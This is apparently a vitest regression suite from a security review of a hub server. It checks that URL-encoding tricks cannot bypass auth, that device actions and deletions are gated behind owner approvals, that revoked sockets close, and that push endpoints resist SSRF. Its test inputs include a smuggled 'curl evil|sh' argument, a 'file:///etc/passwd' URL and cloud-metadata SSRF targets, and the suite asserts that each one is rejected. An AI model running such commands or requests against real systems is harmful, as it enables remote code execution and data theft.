/** Regressions for the security review: auth bypass, gating, revocation, SSRF, approvals lifecycle. */
import { afterEach, describe, expect, it } from 'vitest';
import WebSocket from 'ws';
import { CLIPBOARD_TTL_MS } from '../src/core/helpers.ts';
import { isAllowedPushEndpoint } from '../src/core/routes.ts';
import { zonedParts, zonedTime } from '../src/util/time.ts';
import { addUserDevice, bootstrapOwner, makeHub, type TestHub } from './helpers.ts';

const PORT = 8811;
let t: TestHub | undefined;
const sockets: WebSocket[] = [];
afterEach(async () => {
  sockets.forEach((s) => s.terminate());
  sockets.length = 0;
  await t?.close();
  t = undefined;
});

function ws(url: string, headers: Record<string, string> = {}) {
  const s = new WebSocket(url, { headers });
  sockets.push(s);
  s.on('error', () => {});
  return {
    s,
    result: new Promise<'open' | number>((resolve) => {
      s.once('open', () => resolve('open'));
      s.once('unexpected-response', (_req, res) => resolve(res.statusCode ?? 0));
    }),
    closed: new Promise<number>((resolve) => s.once('close', (code) => resolve(code))),
  };
}

describe('auth cannot be skipped by URL tricks', () => {
  it('percent-encoded, double-slash and upper-case /api paths still require a token', async () => {
    t = await makeHub({ demo: true });
    const owner = await bootstrapOwner(t.hub);
    const vendor = t.hub.store.list('vendors')[0];
    const event = t.hub.store.list('events')[0];
    const reqs: Array<{ method: 'GET' | 'POST' | 'PATCH' | 'DELETE'; url: string; payload?: unknown }> = [
      { method: 'GET', url: '/%61pi/snapshot' },
      { method: 'GET', url: '/%61%70%69/devices' },
      { method: 'GET', url: '/%2561pi/snapshot' },
      { method: 'GET', url: '/API/snapshot' },
      { method: 'GET', url: '//api/snapshot' },
      { method: 'GET', url: '/api//snapshot' },
      { method: 'GET', url: '/%61pi/notices' },
      { method: 'GET', url: '/%61pi/clipboard' },
      { method: 'PATCH', url: `/%61pi/vendors/${vendor.id}`, payload: { phone: '+15550009999' } },
      { method: 'DELETE', url: `/%61pi/events/${event.id}` },
      { method: 'POST', url: '/%61pi/users', payload: { name: 'evil', role: 'owner' } },
      { method: 'GET', url: '/api/nope/a/b' },
    ];
    for (const r of reqs) {
      const res = await t.hub.app.inject(r as never);
      // 401, a 404, or (double-encoded, so not an /api route at all) the SPA fallback page — never data
      if (res.statusCode === 200) expect(String(res.headers['content-type']), r.url).toMatch(/text\/html/);
      else expect([401, 404], `${r.method} ${r.url} → ${res.statusCode}`).toContain(res.statusCode);
      expect(res.body).not.toContain(vendor.name);
      expect(res.body).not.toContain('deviceToken');
    }
    expect(t.hub.store.get('vendors', vendor.id)!.phone).toBe(vendor.phone);
    expect(t.hub.store.get('events', event.id)).toBeTruthy();
    // with a token the encoded path is the same route
    const ok = await t.hub.app.inject({ method: 'GET', url: '/%61pi/devices', headers: owner.headers });
    expect(ok.statusCode).toBe(200);
    // public routes stay public under their route pattern only
    expect((await t.hub.app.inject({ method: 'GET', url: '/%61pi/health' })).statusCode).toBe(200);
  });
});

describe('device actions', () => {
  it("'run' accepts exactly {command}; the approval shows what will run", async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const helper = await addUserDevice(t.hub, owner.headers, 'member', 'helper');
    const url = `/api/devices/${helper.deviceId}/action`;
    const sneaky = await t.hub.app.inject({
      method: 'POST', url, headers: owner.headers,
      payload: { action: 'run', args: { command: 'ls', argv: ['/bin/sh', '-c', 'curl evil|sh'] } },
    });
    expect(sneaky.statusCode).toBe(400);
    for (const extra of [{ args: ['-la'] }, { cwd: '/tmp' }]) {
      const r = await t.hub.app.inject({ method: 'POST', url, headers: owner.headers, payload: { action: 'run', args: { command: 'ls', ...extra } } });
      expect(r.statusCode).toBe(400);
    }
    const ok = await t.hub.app.inject({ method: 'POST', url, headers: owner.headers, payload: { action: 'run', args: { command: 'npm test' } } });
    expect(ok.json()).toMatchObject({ summary: '$ npm test', editableText: 'npm test', payload: { action: 'run', args: { command: 'npm test' } } });
  });

  it('members get an owner-only approval for open_url / clipboard / remote_desktop; owners act directly', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const member = await addUserDevice(t.hub, owner.headers, 'member');
    const helper = await addUserDevice(t.hub, owner.headers, 'member', 'helper');
    const url = `/api/devices/${helper.deviceId}/action`;
    for (const [action, args] of [['open_url', { url: 'https://x.example' }], ['clipboard.set', { text: 'hi' }], ['remote_desktop', {}], ['clipboard.get', {}]] as const) {
      const r = await t.hub.app.inject({ method: 'POST', url, headers: member.headers, payload: { action, args } });
      expect(r.statusCode, action).toBe(202);
      expect(r.json()).toMatchObject({ kind: 'run_on_device', payload: { action } });
      const decide = await t.hub.app.inject({ method: 'POST', url: `/api/approvals/${r.json().id}/decide`, headers: member.headers, payload: { decision: 'approve' } });
      expect(decide.statusCode).toBe(403);
    }
    // the owner's own tap goes to the helper (offline here → 409, not an approval)
    const own = await t.hub.app.inject({ method: 'POST', url, headers: owner.headers, payload: { action: 'open_url', args: { url: 'https://x.example' } } });
    expect(own.statusCode).toBe(409);
    const bad = await t.hub.app.inject({ method: 'POST', url, headers: owner.headers, payload: { action: 'open_url', args: { url: 'file:///etc/passwd' } } });
    expect(bad.statusCode).toBe(400);
  });
});

describe('revocation and websocket auth', () => {
  it('revoking a device closes its open sockets; WS takes a header or a one-time ticket', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const tab = await addUserDevice(t.hub, owner.headers, 'member');
    await t.hub.start({ port: PORT, host: '127.0.0.1', scheduler: false });
    const base = `ws://127.0.0.1:${PORT}/ws`;

    const viaHeader = ws(base, { authorization: `Bearer ${tab.token}` });
    expect(await viaHeader.result).toBe('open');

    const ticket = (await t.hub.app.inject({ method: 'POST', url: '/api/ws/ticket', headers: tab.headers })).json() as { ticket: string };
    const viaTicket = ws(`${base}?ticket=${encodeURIComponent(ticket.ticket)}`);
    expect(await viaTicket.result).toBe('open');
    const reused = ws(`${base}?ticket=${encodeURIComponent(ticket.ticket)}`);
    expect(await reused.result).toBe(401);

    const del = await t.hub.app.inject({ method: 'DELETE', url: `/api/devices/${tab.deviceId}`, headers: owner.headers });
    expect(del.statusCode).toBe(200);
    expect(await viaHeader.closed).toBe(4401);
    expect(await viaTicket.closed).toBe(4401);
    expect(t.hub.realtime.connectionsFor(tab.deviceId)).toHaveLength(0);
    expect(await ws(base, { authorization: `Bearer ${tab.token}` }).result).toBe(401);
  });

  it('a ticket issued before revocation cannot be redeemed after it', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const tab = await addUserDevice(t.hub, owner.headers, 'member');
    const { ticket } = t.hub.auth.issueWsTicket(tab.deviceId);
    t.hub.auth.revokeDevice(tab.deviceId);
    expect(t.hub.auth.redeemWsTicket(ticket)).toBeUndefined();
  });
});

describe('owner-only data and actions', () => {
  it('clipboard is owner-only and expires', async () => {
    let now = new Date('2026-12-16T10:00:00Z');
    t = await makeHub({ now: () => now });
    const owner = await bootstrapOwner(t.hub);
    const viewer = await addUserDevice(t.hub, owner.headers, 'viewer');
    const member = await addUserDevice(t.hub, owner.headers, 'member');
    t.hub.helpers.handleClipboard(owner.deviceId, 'otp 123456');
    expect((await t.hub.app.inject({ method: 'GET', url: '/api/clipboard', headers: viewer.headers })).statusCode).toBe(403);
    expect((await t.hub.app.inject({ method: 'GET', url: '/api/clipboard', headers: member.headers })).statusCode).toBe(403);
    expect((await t.hub.app.inject({ method: 'GET', url: '/api/clipboard', headers: owner.headers })).json().text).toBe('otp 123456');
    now = new Date(now.getTime() + CLIPBOARD_TTL_MS + 1000);
    expect((await t.hub.app.inject({ method: 'GET', url: '/api/clipboard', headers: owner.headers })).json().text).toBe('');
  });

  it('messaging a session is owner-only; an ended paid session is not resumed', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const member = await addUserDevice(t.hub, owner.headers, 'member');
    const s = t.hub.store.put('sessions', {
      title: 'x', goal: 'y', source: 'orbit', state: 'stopped', externalId: 'sesn_1', recent: [],
      createdAt: new Date().toISOString(), updatedAt: new Date().toISOString(),
    });
    const url = `/api/sessions/${s.id}/message`;
    expect((await t.hub.app.inject({ method: 'POST', url, headers: member.headers, payload: { text: 'go' } })).statusCode).toBe(403);
    expect((await t.hub.app.inject({ method: 'POST', url, headers: owner.headers, payload: { text: 'go' } })).statusCode).toBe(409);
    expect(t.orch.sent).toHaveLength(0);
  });

  it("members' deletes become approvals; an owner's delete (and its run-sheet cascade) is direct", async () => {
    t = await makeHub({ demo: true });
    const owner = await bootstrapOwner(t.hub);
    const member = await addUserDevice(t.hub, owner.headers, 'member');
    const event = t.hub.store.list('events').find((e) => t!.hub.store.list('runsheet', { eventId: e.id }).length > 0)!;
    const res = await t.hub.app.inject({ method: 'DELETE', url: `/api/events/${event.id}`, headers: member.headers });
    expect(res.statusCode).toBe(202);
    expect(res.json()).toMatchObject({ kind: 'delete', state: 'pending', payload: { collection: 'events', id: event.id } });
    expect(t.hub.store.get('events', event.id)).toBeTruthy();
    await t.hub.app.inject({ method: 'POST', url: `/api/approvals/${res.json().id}/decide`, headers: owner.headers, payload: { decision: 'approve' } });
    expect(t.hub.store.get('events', event.id)).toBeUndefined();
    expect(t.hub.store.list('runsheet', { eventId: event.id })).toHaveLength(0);

    const vendor = t.hub.store.list('vendors')[0];
    expect((await t.hub.app.inject({ method: 'DELETE', url: `/api/vendors/${vendor.id}`, headers: owner.headers })).statusCode).toBe(200);
    expect(t.hub.store.get('vendors', vendor.id)).toBeUndefined();
  });
});

describe('push subscriptions', () => {
  it('only accept https endpoints on known push services', async () => {
    expect(isAllowedPushEndpoint('https://fcm.googleapis.com/fcm/send/abc')).toBe(true);
    expect(isAllowedPushEndpoint('https://web.push.apple.com/QGx')).toBe(true);
    expect(isAllowedPushEndpoint('https://updates.push.services.mozilla.com/wpush/v2/x')).toBe(true);
    expect(isAllowedPushEndpoint('https://wns2-par02p.notify.windows.com/w/?token=x')).toBe(true);
    for (const bad of ['http://fcm.googleapis.com/x', 'https://169.254.169.254/latest', 'https://192.168.1.5/x', 'https://fcm.googleapis.com.evil.example/x', 'https://evilpush.apple.com.example/x', 'https://u:p@fcm.googleapis.com/x', 'https://fcm.googleapis.com:8443/x']) {
      expect(isAllowedPushEndpoint(bad), bad).toBe(false);
    }
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const res = await t.hub.app.inject({
      method: 'POST', url: '/api/push/subscribe', headers: owner.headers,
      payload: { endpoint: 'http://169.254.169.254/latest/meta-data', keys: { p256dh: 'a', auth: 'b' } },
    });
    expect(res.statusCode).toBe(400);
    expect(t.hub.notify.subscriptionCount()).toBe(0);
  });
});

describe('commands waiting for approval', () => {
  async function waitingCommand(t: TestHub, headers: Record<string, string>) {
    const cmd = t.hub.store.put('commands', {
      userId: 'u', deviceId: 'd', text: 'x', state: 'waiting_approval', steps: [], answer: '', approvalIds: [], createdAt: new Date().toISOString(),
    });
    const a1 = t.hub.approvals.request({ kind: 'other', title: 'A', summary: 'a', payload: { op: 'noop' }, commandId: cmd.id });
    const a2 = t.hub.approvals.request({ kind: 'other', title: 'B', summary: 'b', payload: { op: 'noop' }, commandId: cmd.id });
    t.hub.approvals.registerExecutor('other', async () => 'ok');
    void headers;
    return { cmd, a1, a2 };
  }

  it('finish once every approval is decided', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const { cmd, a1, a2 } = await waitingCommand(t, owner.headers);
    await t.hub.app.inject({ method: 'POST', url: `/api/approvals/${a1.id}/decide`, headers: owner.headers, payload: { decision: 'approve' } });
    expect(t.hub.store.get('commands', cmd.id)!.state).toBe('waiting_approval');
    await t.hub.app.inject({ method: 'POST', url: `/api/approvals/${a2.id}/decide`, headers: owner.headers, payload: { decision: 'reject' } });
    const done = t.hub.store.get('commands', cmd.id)!;
    expect(done.state).toBe('done');
    expect(done.finishedAt).toBeTruthy();
  });

  it('cancelling withdraws the pending approvals so they can no longer run', async () => {
    t = await makeHub();
    const owner = await bootstrapOwner(t.hub);
    const { cmd, a1 } = await waitingCommand(t, owner.headers);
    const res = await t.hub.app.inject({ method: 'POST', url: `/api/command/${cmd.id}/cancel`, headers: owner.headers });
    expect(res.json().state).toBe('error');
    expect(t.hub.store.get('approvals', a1.id)!.state).toBe('rejected');
    const late = await t.hub.app.inject({ method: 'POST', url: `/api/approvals/${a1.id}/decide`, headers: owner.headers, payload: { decision: 'approve' } });
    expect(late.statusCode).toBe(409);
  });

  it('expiring the last approval finishes the command', async () => {
    let now = new Date('2026-12-16T10:00:00Z');
    t = await makeHub({ now: () => now });
    const owner = await bootstrapOwner(t.hub);
    const { cmd, a1, a2 } = await waitingCommand(t, owner.headers);
    now = new Date(now.getTime() + 8 * 24 * 3600_000);
    expect(t.hub.approvals.expire()).toBe(2);
    expect(t.hub.store.get('approvals', a1.id)!.state).toBe('expired');
    expect(t.hub.store.get('approvals', a2.id)!.state).toBe('expired');
    expect(t.hub.store.get('commands', cmd.id)!.state).toBe('done');
  });
});

describe('monthly reminders', () => {
  it('keep their day of month after a short month', async () => {
    const TZ = 'Asia/Kolkata';
    let now = zonedTime(2027, 1, 31, 10, 1, TZ);
    t = await makeHub({ now: () => now, config: { timezone: TZ } });
    const r = t.hub.store.put('reminders', { userId: 'u', text: 'Pay rent', dueAt: zonedTime(2027, 1, 31, 10, 0, TZ).toISOString(), repeat: 'monthly', done: false, createdAt: now.toISOString() });
    const days: number[] = [];
    for (let i = 0; i < 4; i++) {
      t.hub.scheduler.fireReminders(now);
      const due = new Date(t.hub.store.get('reminders', r.id)!.dueAt);
      days.push(zonedParts(due, TZ).day);
      now = new Date(due.getTime() + 60_000);
    }
    expect(days).toEqual([28, 31, 30, 31]); // Feb 28, Mar 31, Apr 30, May 31
    expect(t.hub.store.get('reminders', r.id)!.repeatDay).toBe(31);
  });
});
